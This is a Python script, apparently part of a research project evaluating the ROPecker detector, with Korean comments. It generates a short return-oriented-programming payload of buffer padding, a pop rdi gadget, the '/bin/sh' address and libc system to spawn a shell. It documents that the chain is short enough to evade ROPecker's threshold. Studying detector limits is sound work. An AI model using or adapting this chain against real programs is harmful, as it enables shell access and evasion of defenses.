#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
make_short.py — 짧은 페이로드 생성기 (E9, §IX-C 미탐)  [collect / 안세진]

이슈 #13 5번: E9 = 6주차 원래 짧은 페이로드(pop rdi; ret + system)의 실제 트레이스.
논문 §IX-C: 연쇄가 짧으면(임계값 미만) ROPecker 가 탐지하지 못한다(알려진 한계).

체인: [패딩 72] + pop_rdi; ret + "/bin/sh"주소 + system
  측정 연쇄 = vuln ret(1) + pop_rdi(1) = 2. system 은 함수 호출이라 gadget 아님.
  연쇄 2 << T=11 → 미탐(정상 오판). 이것이 §IX-C 한계의 실제 재현이다.

사용:
  python3 collect/make_short.py --scan --out collect/inputs/e9-short-system.txt
"""
import argparse
import struct
import sys
from pathlib import Path

try:
    from make_f2_violation import LIBC_BASE, TRUSTED_CMD, VULN_BUF_TO_RET, scan_libc
except ImportError:
    sys.stderr.write("make_f2_violation.py 를 같은 폴더(collect/)에 두세요.\n")
    raise

SYSTEM_OFF = 0x50d00  # libc 의 system 오프셋(이 sysroot libc 기준; --scan 로 검증)


def p64(v):
    return struct.pack("<Q", v)


def find_system(sysroot_libc, base):
    from elftools.elf.elffile import ELFFile
    with open(sysroot_libc, "rb") as f:
        elf = ELFFile(f)
        for s in elf.iter_sections():
            if s.name in (".dynsym", ".symtab"):
                for sym in s.iter_symbols():
                    if sym.name == "system" and sym["st_value"]:
                        return base + sym["st_value"]
    raise RuntimeError("libc 에서 system 심볼을 못 찾음")


def main(argv=None):
    ap = argparse.ArgumentParser(description="짧은 system 체인 생성(E9)")
    ap.add_argument("--out", default="collect/inputs/e9-short-system.txt")
    ap.add_argument("--scan", action="store_true")
    ap.add_argument("--sysroot-libc",
                    default="target/sysroot/lib/x86_64-linux-gnu/libc.so.6")
    ap.add_argument("--libc-base", default=hex(LIBC_BASE))
    args = ap.parse_args(argv)

    base = int(args.libc_base, 16)
    if args.scan:
        g = scan_libc(Path(args.sysroot_libc), base)
        pop_rdi = g["pop_rdi"]
        ret = g["ret"]
        system = find_system(args.sysroot_libc, base)
    else:
        from make_f2_violation import BARE_RET, POP_RDI_RET
        pop_rdi = POP_RDI_RET
        ret = BARE_RET
        system = base + SYSTEM_OFF

    chain = b"A" * VULN_BUF_TO_RET
    # system 은 호출 시 스택 16바이트 정렬을 요구할 수 있어 ret 1개로 정렬 보정
    chain += p64(ret)                        # 정렬용 ret (연쇄에 안 세도 되게 가벼움)
    chain += p64(pop_rdi) + p64(TRUSTED_CMD)  # rdi = "/bin/sh"
    chain += p64(system)                      # system("/bin/sh")
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(chain)

    print(f"[make_short] wrote {out} ({len(chain)} bytes)")
    print(f"  정렬 ret     : {hex(ret)}")
    print(f"  pop rdi; ret : {hex(pop_rdi)} -> rdi={hex(TRUSTED_CMD)} (/bin/sh)")
    print(f"  system       : {hex(system)}")
    print("  측정 연쇄 예상: 2~3 (<< T=11) → 미탐(§IX-C). 수집 뒤 run_cases 로 확인")
    return 0


if __name__ == "__main__":
    sys.exit(main())
